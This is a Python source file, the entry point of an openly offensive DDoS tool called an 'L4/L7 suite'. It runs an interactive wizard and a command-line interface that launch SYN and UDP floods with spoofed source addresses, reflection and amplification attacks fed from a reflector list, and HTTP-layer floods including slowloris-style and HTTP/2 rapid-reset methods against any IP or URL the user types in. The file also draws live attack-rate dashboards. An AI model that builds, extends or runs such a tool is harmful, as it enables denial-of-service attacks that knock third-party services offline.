#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ddos.py - L4/L7 suite, command-deck edition. Entry point.

    python ddos.py                      typed-command console + dashboard
    python ddos.py --list               print every method
    python ddos.py l4 syn --target IP   direct run, dashboard
    python ddos.py l7 get --url URL     direct run, dashboard
    python ddos.py l4 udp ... --plain   single-line stats, pipe-friendly

Console commands (typed, Enter to run, Tab completes, Up/Down history):
    use <method>            select a method
    set <key> <value>       target, port, workers, concurrency, url, ...
    target 10.0.0.5         shorthand for set target 10.0.0.5
    run                     start with the typed config
    list [l4|amp|l7]        methods
    info <method>           one method, full description
    theme <name>            penguin | cyan | matrix | ember | violet
    clear / help / exit
"""

import argparse
import re
import sys
import time
from collections import deque

import engine
import ui
from methods import METHODS, LAYER_LABEL, by_key, grouped

RAW = set(engine.RAW_METHODS)
VERSION = "3.0"

# ----------------------------------------------------------------------------- method sets

def l4_methods():
    return [m["key"] for m in METHODS if m["layer"] in ("l4", "amp")]


def l7_methods():
    return [m["key"] for m in METHODS if m["layer"] == "l7"]


def all_keys():
    return [m["key"] for m in METHODS]

# ----------------------------------------------------------------------------- cfg

def base_cfg(m, target, port, duration):
    cfg = {
        "method": m["key"],
        "layer": m["layer"],
        "target": target,
        "port": port or m.get("port") or 80,
        "duration": duration or 0,
        "src": None,
        "src_range": None,
        "size": 1472 if m["key"] == "udp-gbps" else (1400 if m["key"] == "udpbig" else 1200),
        "amp_port": 0,
        "amp_query": ".",
        "amp_type": 255,
        "reflectors": "reflectors.txt",
        "workers": 8,
        "payload": None,
    }
    if m["layer"] == "l7":
        cfg.update({"host": None, "tls": False, "path": "/", "host_header": None,
                    "concurrency": 200, "pipeline": 8, "post_size": 4096,
                    "timeout": 6.0, "read": 0, "interval": 8.0, "streams": 200})
    return cfg


def parse_url(cfg, url):
    from urllib.parse import urlsplit
    u = urlsplit(url if "://" in url else "http://" + url)
    cfg["tls"] = (u.scheme or "http").lower() == "https"
    cfg["host"] = u.hostname
    cfg["port"] = u.port or (443 if cfg["tls"] else 80)
    cfg["path"] = u.path or "/"
    if u.query:
        cfg["path"] += "?" + u.query
    cfg["host_header"] = u.netloc or u.hostname
    return cfg


def target_label(cfg):
    if cfg["layer"] == "l7":
        return "%s%s" % (cfg["host"], "" if cfg["port"] in (80, 443) else ":%d" % cfg["port"])
    return "%s:%d" % (cfg["target"], cfg["port"])


def source_label(cfg):
    if cfg["method"] in RAW or cfg["method"].startswith("amp:"):
        if cfg.get("src"):
            return "pinned " + cfg["src"]
        if cfg.get("src_range"):
            return "range " + cfg["src_range"]
        return "spoofed · random"
    if cfg["layer"] == "l7":
        return "direct · tls" if cfg.get("tls") else "direct"
    return "local socket"

# ----------------------------------------------------------------------------- loops

def plain_loop(eng, cfg, duration):
    unit = "req/s" if cfg["layer"] == "l7" else "pkt/s"
    t0 = time.time()
    last = 0
    try:
        while True:
            time.sleep(1.0)
            s = eng.snapshot()
            now = time.time()
            rate = s["sent"] - last
            last = s["sent"]
            el = now - t0
            sys.stdout.write("\r[%7.1fs] %10s %s   total %s   err %s   "
                             % (el, "{:,}".format(rate), unit,
                                "{:,}".format(s["sent"]), "{:,}".format(s["errors"])))
            sys.stdout.flush()
            if duration and el >= duration:
                break
    except KeyboardInterrupt:
        pass
    print()


def dashboard_loop(eng, cfg, duration, theme_name):
    t = ui.Theme(theme_name)
    W, H = ui.size()
    keys = ui.Keys()
    keys.raw()
    ui.enter_alt()

    history = deque(maxlen=max(20, W - 14))
    last_sent = 0
    last_t = time.time()
    bucket, bucket_t = [], time.time()
    peak = 0.0
    t0 = time.time()
    phase = 0.0
    result = "done"

    meta = {
        "layer": cfg["layer"],
        "method_label": by_key(cfg["method"])["label"],
        "target": target_label(cfg),
        "source": source_label(cfg),
        "needs": by_key(cfg["method"]).get("needs"),
        "spoof": cfg["method"] in RAW or cfg["method"].startswith("amp:"),
        "history": [],
    }

    try:
        while True:
            time.sleep(0.1)
            s = eng.snapshot()
            now = time.time()
            dt = max(1e-6, now - last_t)
            inst = (s["sent"] - last_sent) / dt
            last_sent = s["sent"]
            last_t = now
            peak = max(peak, inst)
            bucket.append(inst)

            if now - bucket_t >= 1.0:
                history.append(sum(bucket) / len(bucket))
                bucket, bucket_t = [], now

            st = dict(meta)
            st.update(s)
            st["peak"] = peak
            st["rate"] = sum(bucket) / len(bucket) if bucket else (history[-1] if history else 0)
            st["history"] = list(history)
            st["elapsed"] = now - t0

            ui.draw(ui.render_dashboard(st, t, W, H, phase))
            phase = (phase + 0.03) % 1.0

            k = keys.poll()
            if k is None:
                pass
            elif k in ("q", "Q", "esc"):
                result = "quit"
                break
            elif k in ("p", "P"):
                eng.toggle_pause()
            elif k in ("r", "R"):
                eng.reset()
                last_sent, peak, bucket = 0, 0.0, []
                history = deque(maxlen=history.maxlen)
            elif k in ("t", "T"):
                idx = (ui.THEMES.index(t.name) + 1) % len(ui.THEMES)
                t = ui.Theme(ui.THEMES[idx])

            if duration and now - t0 >= duration:
                break
    except KeyboardInterrupt:
        result = "quit"
    finally:
        eng.stop()
        ui.exit_alt()
        keys.cooked()

    s = eng.snapshot()
    s.update(meta)
    s["peak"] = peak
    s["elapsed"] = max(0.001, time.time() - t0)
    ui.out(ui.render_summary(s, t, ui.size()[0]) + "\n")
    return result

# ----------------------------------------------------------------------------- run

def run_cfg(cfg, theme, plain=False):
    problem = engine.check_platform(cfg["method"])
    if problem:
        print("\n  " + problem + "\n")
        return "error"

    if cfg["method"] == "h2rapid":
        try:
            import h2  # noqa: F401
        except ImportError:
            print("\n  h2rapid needs the h2 library:  pip install h2\n")
            return "error"

    eng = engine.L7Engine(cfg) if cfg["layer"] == "l7" else engine.L4Engine(cfg)
    eng.start()
    try:
        if plain or not sys.stdout.isatty():
            plain_loop(eng, cfg, cfg["duration"])
            eng.stop()
            return "done"
        return dashboard_loop(eng, cfg, cfg["duration"], theme)
    finally:
        eng.stop()

# ----------------------------------------------------------------------------- console (wizard)

LAYER_METHODS = {
    "l4": ("l4",),
    "amp": ("amp",),
    "l7": ("l7",),
}


def _layer_title(layer):
    return {"l4": "l4", "amp": "amp", "l7": "l7"}[layer]


def _usage_for(m):
    if m["layer"] == "l7":
        tail = " [c p d]"
        if m["key"] in ("slow", "slowpost"):
            tail = " [c i d]"
        elif m["key"] == "h2rapid":
            tail = " [c k d]"
        return "url" + tail
    if m["layer"] == "amp":
        return "ip [d]"
    if m["key"] == "udpcustom":
        return "ip port [w d] payload"
    return "ip port [w d s]"


def help_lines():
    out = [
        ("head", "HOW TO TYPE"),
        ("key", "  answer the questions — layer, method, then its fields."),
        ("key", "  blank line = use the [default] shown in the question."),
        ("key", "  back = previous question    reset = start over"),
        ("key", "  l4 / l7 / amp or any method name at any time = jump there"),
        ("key", "  help / theme / clear / exit work at every question"),
        ("head", "METHODS  (%d)" % len(METHODS)),
    ]
    for layer, methods in grouped():
        names = [m["key"].split(":", 1)[1] if layer == "amp" else m["key"] for m in methods]
        cur = ""
        for n in names:
            if cur and len(cur) + 1 + len(n) > 76:
                out.append(("info", "         " + cur))
                cur = n
            else:
                cur = (cur + " " + n) if cur else n
        if cur:
            out.append(("info", "  %-4s   " % layer + cur))
    return out


def new_state(theme_name):
    return {
        "step": "layer",
        "draft": {},
        "theme": theme_name,
        "buf": "", "history": [], "sel": 0,
        "log": [("info", "hello — pick l4 or l7 below, or type a method name to jump straight in"),
                ("info", "type help for every method and command")],
    }


def _next_steps(state):
    """Ordered question names given what's already chosen."""
    d = state["draft"]
    m = d.get("m")
    if not m:
        return []
    if m["layer"] == "l7":
        seq = ["url", "concurrency"]
        if m["key"] in ("slow", "slowpost"):
            seq.append("interval")
        if m["key"] == "h2rapid":
            seq.append("streams")
        seq.append("duration")
        return seq
    if m["layer"] == "amp":
        return ["target", "duration"]
    seq = ["target", "port"]
    if m["key"] == "udpcustom":
        seq.append("payload")
    return seq + ["workers", "duration"]


def question_for(state):
    step = state["step"]
    d = state["draft"]
    if step == "layer":
        return "choose what you wanna use:  l4 or l7   (amp too — or type a method name)"
    if step == "method":
        layer = d.get("layer")
        return "which %s method?   (type help for the full list)" % (layer or "method")
    m = d.get("m")
    if step == "target":
        return "ip"
    if step == "port":
        return "port  [%s]" % (m.get("port") or 80)
    if step == "payload":
        return "payload  text or hex:0011aabb  [random]"
    if step == "workers":
        return "workers  [8]"
    if step == "duration":
        return "duration seconds  [0 = until q]"
    if step == "url":
        return "url   (e.g. https://target.tld/)"
    if step == "concurrency":
        return "concurrency  [200]"
    if step == "interval":
        return "interval seconds  [8]"
    if step == "streams":
        return "h2 streams  [200]"
    return ""


def _say(state, kind, text):
    state["log"].append((kind, text))


def _show_methods(state, layer):
    _say(state, "ok", "great, these are the %s methods:" % _layer_title(layer))
    names = [m["key"].split(":", 1)[1] if layer == "amp" else m["key"]
             for m in METHODS if m["layer"] == layer]
    rows, cur = [], ""
    for n in names:
        if cur and len(cur) + 1 + len(n) > 86:
            rows.append(cur)
            cur = n
        else:
            cur = (cur + " " + n) if cur else n
    if cur:
        rows.append(cur)
    for row in rows:
        _say(state, "info", "  " + row)


def _cfg_from_draft(d):
    m = d["m"]
    dur = d.get("duration", 0)
    if m["layer"] == "l7":
        cfg = base_cfg(m, None, None, dur)
        cfg = parse_url(cfg, d["url"])
        cfg["concurrency"] = d.get("concurrency", 200)
        if m["key"] in ("slow", "slowpost"):
            cfg["interval"] = d.get("interval", 8.0)
        if m["key"] == "h2rapid":
            cfg["streams"] = d.get("streams", 200)
    else:
        cfg = base_cfg(m, d["target"], d.get("port") or m.get("port"), dur)
        cfg["workers"] = d.get("workers", 8)
        if m["key"] == "udpcustom":
            cfg["payload"] = d.get("payload")
    return cfg


def _int_in(text, lo, hi, default, name):
    if text == "":
        return default, None
    try:
        v = int(text)
    except ValueError:
        return None, "%s must be a number" % name
    if v < lo or v > hi:
        return None, "%s must be %d..%d" % (name, lo, hi)
    return v, None


def _layer_of(text):
    t = text.strip().lower()
    if t in ("l4", "layer4", "layer 4", "l 4"):
        return "l4"
    if t in ("l7", "layer7", "layer 7", "l 7"):
        return "l7"
    if t in ("amp", "amplification", "amplify", "amplifier"):
        return "amp"
    return None


def answer(state, text):
    """Advance the wizard. Returns 'run' | 'back' | None."""
    step = state["step"]
    d = state["draft"]

    # --- anywhere shortcuts: layer name or method name restarts from there
    lay = _layer_of(text)
    if lay and step != "layer":
        d.clear()
        d["layer"] = lay
        _say(state, "ok", "ok — back to %s, pick a method" % lay)
        _show_methods(state, lay)
        state["step"] = "method"
        return None

    jump = by_key(text.strip().lower())
    if jump is not None and step not in ("method",):
        if d.get("layer") != jump["layer"]:
            d.clear()
            d["layer"] = jump["layer"]
            _show_methods(state, jump["layer"])
        state["step"] = "method"
        step = "method"

    if step == "layer":
        low = _layer_of(text)
        if low is None:
            _say(state, "err", "type l4 or l7   (amp also works)")
            return None
        d.clear()
        d["layer"] = low
        _show_methods(state, low)
        state["step"] = "method"
        return None

    if step == "method":
        m = by_key(text.strip().lower())
        if m is None:
            _say(state, "err", "unknown method '%s' — pick a name from the list" % text)
            return None
        layer = d.get("layer")
        if layer in ("l4", "l7", "amp") and m["layer"] != layer:
            d.clear()
            d["layer"] = m["layer"]
            _say(state, "ok", "ok — switched to %s" % m["layer"])
            _show_methods(state, m["layer"])
            layer = m["layer"]
        d["m"] = m
        _say(state, "ok", "method: %s — %s" % (m["label"], m["desc"].split(". ")[0] + "."))
        state["step"] = _next_steps(state)[0]
        return None

    m = d.get("m")
    if step == "target":
        if not text.strip():
            _say(state, "err", "ip can't be empty")
            return None
        d["target"] = text.strip()
    elif step == "port":
        v, err = _int_in(text.strip(), 1, 65535, m.get("port") or 80, "port")
        if err:
            _say(state, "err", err)
            return None
        d["port"] = v
    elif step == "payload":
        raw = text.strip()
        if raw.lower().startswith("hex:"):
            try:
                bytes.fromhex("".join(raw[4:].split()))
            except ValueError:
                _say(state, "err", "hex payload has non-hex characters")
                return None
        d["payload"] = raw or None
    elif step == "workers":
        v, err = _int_in(text.strip(), 1, 512, 8, "workers")
        if err:
            _say(state, "err", err)
            return None
        d["workers"] = v
    elif step == "duration":
        v, err = _int_in(text.strip(), 0, 86400, 0, "duration")
        if err:
            _say(state, "err", err)
            return None
        d["duration"] = v
    elif step == "url":
        u = text.strip()
        if not u:
            _say(state, "err", "url can't be empty")
            return None
        try:
            from urllib.parse import urlsplit
            if not urlsplit(u if "://" in u else "http://" + u).hostname:
                raise ValueError
        except Exception:
            _say(state, "err", "that url doesn't parse — try https://target.tld/")
            return None
        d["url"] = u
    elif step == "concurrency":
        v, err = _int_in(text.strip(), 1, 20000, 200, "concurrency")
        if err:
            _say(state, "err", err)
            return None
        d["concurrency"] = v
    elif step == "interval":
        raw = text.strip()
        if raw == "":
            d["interval"] = 8.0
        else:
            try:
                d["interval"] = float(raw)
            except ValueError:
                _say(state, "err", "interval must be a number")
                return None
    elif step == "streams":
        v, err = _int_in(text.strip(), 1, 100000, 200, "streams")
        if err:
            _say(state, "err", err)
            return None
        d["streams"] = v
    else:
        return None

    seq = _next_steps(state)
    idx = seq.index(step)
    if idx + 1 < len(seq):
        state["step"] = seq[idx + 1]
        return None
    return "run"


def _step_back(state):
    step = state["step"]
    d = state["draft"]
    if step == "layer":
        return False
    if step == "method":
        state["step"] = "layer"
        d.clear()
        return True
    seq = _next_steps(state)
    if step in seq and seq.index(step) > 0:
        state["step"] = seq[seq.index(step) - 1]
        return True
    state["step"] = "method"
    return True


def check_cfg(cfg):
    problem = engine.check_platform(cfg["method"])
    if problem:
        return problem
    if cfg["method"] == "h2rapid":
        try:
            import h2  # noqa: F401
        except ImportError:
            return "h2rapid needs h2 - pip install h2"
    if cfg["layer"] == "amp" and not engine.load_reflectors(cfg.get("reflectors")):
        return "no reflectors loaded - fill %s first" % cfg.get("reflectors")
    return None


def _reset_wizard(state):
    state["step"] = "layer"
    state["draft"] = {}


def console(theme_name="penguin"):
    t = ui.Theme(theme_name)
    state = new_state(theme_name)
    keys = ui.Keys()
    keys.raw()
    ui.enter_alt()
    phase = 0.0
    dirty = True
    last_draw = 0.0
    try:
        while True:
            now = time.time()
            if dirty or now - last_draw >= 0.12:
                W, H = ui.size()
                state["question"] = question_for(state)
                ui.draw(ui.render_console(state, t, W, H, phase))
                phase = (phase + 0.03) % 1.0
                last_draw = now
                dirty = False
            k = keys.poll(0.05)
            if k is None:
                time.sleep(0.03)
                continue
            dirty = True
            if k == "esc":
                state["buf"] = ""
            elif k == "backspace":
                state["buf"] = state["buf"][:-1]
            elif k == "up":
                hist = state["history"]
                if hist:
                    state["sel"] = max(0, state["sel"] - 1)
                    state["buf"] = hist[state["sel"]]
            elif k == "down":
                hist = state["history"]
                if hist and state["sel"] < len(hist) - 1:
                    state["sel"] += 1
                    state["buf"] = hist[state["sel"]]
                else:
                    state["sel"] = len(hist)
                    state["buf"] = ""
            elif k == "enter":
                line = state["buf"].strip()
                state["buf"] = ""
                state["sel"] = len(state["history"])
                state["history"].append(line)
                low = line.lower()
                if low in ("exit", "quit"):
                    break
                if low == "help":
                    state["log"] = [("cmd", "help")] + help_lines()
                    continue
                if low == "clear":
                    state["log"] = []
                    continue
                if low == "back":
                    _step_back(state)
                    continue
                if low in ("reset", "start", "start over", "restart"):
                    _reset_wizard(state)
                    state["log"] = [("ok", "wizard reset — choose l4 or l7")]
                    continue
                if low == "theme" or low.startswith("theme "):
                    name = line.split(None, 1)[1].strip() if " " in line else ""
                    if name in ui.THEMES:
                        state["theme"] = name
                        t = ui.Theme(name)
                        _say(state, "ok", "theme = " + name)
                    else:
                        _say(state, "err", "usage: theme penguin|cyan|matrix|ember|violet")
                    continue
                _say(state, "cmd", line if line else "(default)")
                res = answer(state, line)
                if res != "run":
                    continue
                cfg = _cfg_from_draft(state["draft"])
                problem = check_cfg(cfg)
                if problem:
                    _say(state, "err", problem)
                    continue
                ui.exit_alt()
                keys.cooked()
                result = run_cfg(cfg, state["theme"])
                _reset_wizard(state)
                state["log"] = [("ok" if result == "done" else "err", "session %s" % result),
                                ("info", "start another one")]
                keys.raw()
                ui.enter_alt()
                phase = 0.0
                dirty = True
            elif len(k) == 1 and k.isprintable() and len(state["buf"]) < 120:
                state["buf"] += k
                dirty = True
    finally:
        ui.exit_alt()
        keys.cooked()
    return None


# ----------------------------------------------------------------------------- cli

def print_list():
    print()
    print("  %-14s %-10s %-24s %-12s %s" % ("KEY", "LAYER", "LABEL", "NEEDS", "PORT"))
    print("  " + "─" * 76)
    for layer, methods in grouped():
        print("  " + LAYER_LABEL[layer])
        for m in methods:
            print("  %-14s %-10s %-24s %-12s %s" %
                  (m["key"], m["layer"], m["label"], m["needs"], m.get("port", "")))
    print()


def build_parser():
    p = argparse.ArgumentParser(
        prog="ddos.py",
        description="L4/L7 suite v%s - command deck edition. No arguments = console." % VERSION)
    p.add_argument("--list", action="store_true", help="print every method and exit")
    p.add_argument("--theme", default="penguin", choices=ui.THEMES, help="palette")
    p.add_argument("--plain", action="store_true", help="single-line stats, no dashboard")
    sub = p.add_subparsers(dest="layer")

    def _common(sp):
        # accepted before OR after the subcommand; None means "not given here"
        sp.add_argument("--theme", default=None, choices=ui.THEMES, help="palette")
        sp.add_argument("--plain", dest="plain_sub", action="store_true",
                        help="single-line stats, no dashboard")

    a4 = sub.add_parser("l4", help="packet layer")
    _common(a4)
    a4.add_argument("method", choices=l4_methods())
    a4.add_argument("--target", required=True)
    a4.add_argument("--port", type=int, default=0)
    a4.add_argument("-w", "--workers", type=int, default=8)
    a4.add_argument("--duration", type=int, default=0)
    a4.add_argument("--size", type=int, default=None)
    a4.add_argument("--src")
    a4.add_argument("--src-range")
    a4.add_argument("--amp-port", type=int, default=0)
    a4.add_argument("--amp-query", default=".")
    a4.add_argument("--amp-type", type=int, default=255)
    a4.add_argument("--reflectors", default="reflectors.txt")
    a4.add_argument("--payload", default=None,
                    help="udpcustom payload: plain text or hex:0011aabb")

    a7 = sub.add_parser("l7", help="application layer")
    _common(a7)
    a7.add_argument("method", choices=l7_methods())
    a7.add_argument("--url", required=True)
    a7.add_argument("-c", "--concurrency", type=int, default=200)
    a7.add_argument("--duration", type=int, default=0)
    a7.add_argument("--pipeline", type=int, default=8)
    a7.add_argument("--post-size", type=int, default=4096)
    a7.add_argument("--timeout", type=float, default=6.0)
    a7.add_argument("--read", type=int, default=0)
    a7.add_argument("--interval", type=float, default=8.0)
    a7.add_argument("--streams", type=int, default=200)
    a7.add_argument("--path")
    return p


def main(argv=None):
    ui.init()
    args = build_parser().parse_args(argv)
    theme = getattr(args, "theme", None) or "penguin"
    plain = bool(args.plain or getattr(args, "plain_sub", False))

    if args.list:
        print_list()
        return 0

    if not args.layer:
        if not sys.stdin.isatty():
            print("no subcommand and stdin is not a terminal - use l4/l7 args or --list")
            return 1
        console(theme)
        return 0

    m = by_key(args.method)
    if args.layer == "l7":
        cfg = base_cfg(m, None, None, args.duration)
        cfg = parse_url(cfg, args.url)
        cfg.update({"concurrency": args.concurrency, "pipeline": args.pipeline,
                    "post_size": args.post_size, "timeout": args.timeout,
                    "read": args.read, "interval": args.interval,
                    "streams": args.streams})
        if args.path:
            cfg["path"] = args.path
    else:
        cfg = base_cfg(m, args.target, args.port, args.duration)
        cfg.update({"workers": args.workers,
                    "size": args.size if args.size is not None else cfg["size"],
                    "src": args.src, "src_range": args.src_range,
                    "amp_port": args.amp_port, "amp_query": args.amp_query,
                    "amp_type": args.amp_type, "reflectors": args.reflectors,
                    "payload": args.payload})

    res = run_cfg(cfg, theme, plain=plain)
    return 2 if res == "error" else 0


if __name__ == "__main__":
    sys.exit(main())
